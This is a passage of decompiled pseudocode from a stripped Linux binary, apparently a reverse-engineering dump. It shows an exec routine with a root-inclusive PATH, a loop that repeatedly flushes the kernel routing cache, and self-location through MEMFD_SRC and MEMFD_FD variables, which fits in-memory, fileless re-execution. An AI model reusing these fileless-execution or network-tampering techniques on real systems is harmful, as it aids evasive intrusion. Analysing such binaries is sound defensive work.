    for (; (cVar1 = *pcVar8, cVar1 == '\t' || (cVar1 == ' ')); pcVar8 = pcVar8 + 1) {
    }
    if (cVar1 == '/') {
      bVar2 = 0x2f;
      pcVar9 = pcVar8;
      while ((0x20 < bVar2 || ((0x100000601U >> ((ulong)bVar2 & 0x3f) & 1) == 0))) {
        bVar2 = pcVar9[1];
        pcVar9 = pcVar9 + 1;
      }
      bVar11 = true;
      uVar10 = (long)pcVar9 - (long)pcVar8;
      if ((uVar10 != 0) && (uVar10 < 0x1000)) {
        FUN_01003568(local_1028,pcVar8,uVar10);
        local_1028[uVar10] = 0;
        puVar6 = (undefined1 *)FUN_01015da0(local_1028);
        bVar11 = true;
        if (puVar6 != (undefined1 *)0x0) {
          puVar7 = local_1028 + 1;
          if (puVar6 != local_1028) {
            puVar7 = puVar6;
          }
          *puVar7 = 0;
          iVar4 = FUN_01017e3a(local_1028);
          bVar11 = iVar4 != 0;
        }
      }
    }
    else {
      bVar11 = true;
    }
    if ((bVar11) && (DAT_0101a1c0 != '\0')) {
      FUN_01017e3a(&DAT_0101a1c0);
    }
    FUN_0100d98a(&DAT_01000b24,"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/root")
    ;
    FUN_0101111d(&DAT_01000966,&DAT_0100096b,&DAT_01000adf,param_1,0);
    FUN_01017e0a(0x7f);
    pcVar3 = (code *)swi(3);
    (*pcVar3)();
    return;
  }
  return;
}

// ---- FUN_01008620 @ 01008620 ----

undefined8 FUN_01008620(void)

{
  int iVar1;
  
  if (DAT_0101a1a4 != 0) {
    return 0;
  }
  do {
    if (DAT_0101f380 == 0) {
      return 0;
    }
    iVar1 = FUN_0100dc56("/proc/sys/net/ipv4/route/flush",1);
    if (-1 < iVar1) {
      FUN_01018126(iVar1,"1\n",2);
      FUN_01017e5f(iVar1);
    }
    if (((((((DAT_0101a1a4 == 0) && (FUN_010180d4(100000), DAT_0101a1a4 == 0)) &&
           (FUN_010180d4(100000), DAT_0101a1a4 == 0)) &&
          ((FUN_010180d4(100000), DAT_0101a1a4 == 0 && (FUN_010180d4(100000), DAT_0101a1a4 == 0))))
         && (((FUN_010180d4(100000), DAT_0101a1a4 == 0 &&
              ((FUN_010180d4(100000), DAT_0101a1a4 == 0 && (FUN_010180d4(100000), DAT_0101a1a4 == 0)
               ))) && (FUN_010180d4(100000), DAT_0101a1a4 == 0)))) &&
        ((((FUN_010180d4(100000), DAT_0101a1a4 == 0 && (FUN_010180d4(100000), DAT_0101a1a4 == 0)) &&
          (FUN_010180d4(100000), DAT_0101a1a4 == 0)) &&
         (((FUN_010180d4(100000), DAT_0101a1a4 == 0 && (FUN_010180d4(100000), DAT_0101a1a4 == 0)) &&
          ((FUN_010180d4(100000), DAT_0101a1a4 == 0 &&
           ((FUN_010180d4(100000), DAT_0101a1a4 == 0 && (FUN_010180d4(100000), DAT_0101a1a4 == 0))))
          )))))) &&
       ((FUN_010180d4(100000), DAT_0101a1a4 == 0 &&
        ((FUN_010180d4(100000), DAT_0101a1a4 == 0 && (FUN_010180d4(100000), DAT_0101a1a4 == 0))))))
    {
      FUN_010180d4(100000);
    }
  } while (DAT_0101a1a4 == 0);
  return 0;
}

// ---- FUN_0100d130 @ 0100d130 ----

void FUN_0100d130(undefined1 *param_1)

{
  int iVar1;
  undefined4 uVar2;
  char *pcVar3;
  long lVar4;
  undefined1 auStack_58 [72];
  
  *param_1 = 0;
  pcVar3 = (char *)FUN_0100d888("MEMFD_SRC");
  if ((pcVar3 != (char *)0x0) && (*pcVar3 != '\0')) {
    iVar1 = FUN_01017e10(pcVar3);
    if (iVar1 == 0) {
      FUN_01012d14(param_1,0x1000,&DAT_0100066d,pcVar3);
      return;
    }
  }
  pcVar3 = (char *)FUN_0100d888("MEMFD_FD");
  if ((pcVar3 != (char *)0x0) && (*pcVar3 != '\0')) {
    uVar2 = FUN_01014ff9(pcVar3);
    FUN_01012d14(auStack_58,0x40,"/proc/self/fd/%d",uVar2);
    iVar1 = FUN_01017e10(auStack_58);
    if (iVar1 == 0) {
      FUN_01012d14(param_1,0x1000,&DAT_0100066d,auStack_58);
      return;
    }
  }
  lVar4 = FUN_01018027("/proc/self/exe",param_1,0xfff);
  if (0 < lVar4) {
    param_1[lVar4] = 0;
  }
  return;
}

// ---- FUN_01010c20 @ 01010c20 ----
undefined1  [16] FUN_01010c20(void)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = 0x10;
  auVar1._0_8_ = 0x31;
  return auVar1;
}
